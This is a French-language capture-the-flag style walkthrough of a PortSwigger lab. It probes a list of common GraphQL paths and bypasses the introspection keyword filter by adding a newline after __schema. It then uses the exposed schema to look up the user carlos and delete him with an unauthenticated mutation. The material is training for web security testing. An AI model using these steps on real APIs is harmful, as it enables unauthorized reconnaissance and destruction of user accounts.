---
icon: diagram-project
---

# Découverte d’un endpoint GraphQL caché

### Finding a hidden GraphQL endpoint

{% embed url="https://portswigger.net/web-security/graphql/lab-graphql-find-the-endpoint" %}

**Contexte du laboratoire**

Les fonctionnalités de gestion des utilisateurs de ce laboratoire reposent sur un endpoint GraphQL **caché**.\
Il n’est pas possible de le découvrir simplement en naviguant sur le site, et des **mécanismes de défense contre l’introspection GraphQL** sont en place.

**Objectif :**

* Identifier l’endpoint GraphQL caché
* Supprimer l’utilisateur **carlos**

<figure><img src="../../.gitbook/assets/{7B7755F0-1391-4EA8-AFFE-5575F196C609}.png" alt=""><figcaption></figcaption></figure>

**Reconnaissance initiale**

En naviguant normalement sur l’application, aucun indice visible ne révèle l’utilisation de GraphQL.\
Il est donc nécessaire de tester manuellement les chemins GraphQL les plus courants.

**Tests des routes GraphQL classiques**

Les routes suivantes sont testées

```bash
/graphql
/graphiql
/v1/graphql
/v2/graphql
/v3/graphql
/v1/graphiql
/v2/graphiql
/v3/graphiql
/playground
/v1/playground
/v2/playground
/v3/playground
/api/v1/playground
/api/v2/playground
/api/v3/playground
/console
/api/graphql
/api/graphiql
/explorer
/api/v1/graphql
/api/v2/graphql
/api/v3/graphql
/api/v1/graphiql
/api/v2/graphiql
/api/v3/graphiql
```

La route **`/api`** répond avec le message suivant :

```bash
"Query not present"
```

Cela indique clairement la présence d’un endpoint GraphQL actif.

<figure><img src="../../.gitbook/assets/{CDFC045F-E196-429C-97E0-31B3EF5A9190}.png" alt=""><figcaption></figcaption></figure>

**Vérification du filtrage de l’introspection**

Une requête d’introspection simple est envoyée via l’URL :

```bash
api?query={__schema{types{name}}}
```

Réponse du serveur :

`GraphQL introspection is not allowed, but the query contained __schema or __type`

<figure><img src="../../.gitbook/assets/{B2D6713E-D711-426A-89D7-833C9A581C30}.png" alt=""><figcaption></figcaption></figure>

Le même blocage se produit lors de l’envoi d’une requête d’introspection complète via Burp ou GraphiQL.

{% code overflow="wrap" %}
```bash
query IntrospectionQuery {
    __schema {
        queryType {
            name
        }
        mutationType {
            name
        }
        subscriptionType {
            name
        }
        types {
            ...FullType
        }
        directives {
            name
            description
            locations
            args {
                ...InputValue
            }
        }
    }
}

fragment FullType on __Type {
    kind
    name
    description
    fields(includeDeprecated: true) {
        name
        description
        args {
            ...InputValue
        }
        type {
            ...TypeRef
        }
        isDeprecated
        deprecationReason
    }
    inputFields {
        ...InputValue
    }
    interfaces {
        ...TypeRef
    }
    enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
    }
    possibleTypes {
        ...TypeRef
    }
}

fragment InputValue on __InputValue {
    name
    description
    type {
        ...TypeRef
    }
    defaultValue
}

fragment TypeRef on __Type {
    kind
    name
    ofType {
        kind
        name
        ofType {
            kind
            name
            ofType {
                kind
                name
            }
        }
    }
}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{49FFC8B7-B8D7-4FCA-AF44-0E83D2555692}.png" alt=""><figcaption></figcaption></figure>

**Contournement du blocage de l’introspection**

Pour contourner le filtrage basé sur les mots-clés `__schema` et `__type`, un **saut de ligne** est ajouté avant l’accolade ouvrante :

```graphql
__schema
     {
```

Cette légère modification permet à la requête d’être acceptée et traitée par le serveur.

<figure><img src="../../.gitbook/assets/{3C57BF1F-0427-4631-842C-A5A979D02905}.png" alt=""><figcaption></figcaption></figure>

**Analyse du schéma GraphQL**

Une fois l’introspection acceptée, les requêtes découvertes sont envoyées vers le **sitemap** afin d’être analysées plus facilement.

<figure><img src="../../.gitbook/assets/{78F1AC95-71FB-4567-A71A-A6C009C9C7DF}.png" alt=""><figcaption></figcaption></figure>

Deux requêtes importantes sont identifiées.

<figure><img src="../../.gitbook/assets/{E565331A-0232-46D7-9169-A079C11F3C8F}.png" alt=""><figcaption></figcaption></figure>

**Récupération d’un utilisateur par ID**

Requête permettant d’obtenir le nom d’utilisateur à partir de son identifiant :

```graphql
query($id: Int!) {
  getUser(id: $id) {
    id
    username
  }
}
```

En fournissant l’ID suivant :

```json
{
    "id":3
}
```

On identifie que l’utilisateur avec l’ID **3** correspond à **carlos**.

<figure><img src="../../.gitbook/assets/{ECA5D49B-79B2-4930-A0DE-2D3A89D84B8B}.png" alt=""><figcaption></figcaption></figure>

**Suppression de l’utilisateur carlos**

Une mutation permet de supprimer un utilisateur de l’organisation :

```graphql
mutation($input: DeleteOrganizationUserInput) {
  deleteOrganizationUser(input: $input) {
    user {
      id
      username
    }
  }
}
```

Payload utilisé :

```graphql
{
  "input": {
    "id": 3
  }
}
```

L’utilisateur **carlos** est alors supprimé avec succès.

<figure><img src="../../.gitbook/assets/{166EBBF3-2428-4BF1-B444-A723BC4D058E}.png" alt=""><figcaption></figcaption></figure>
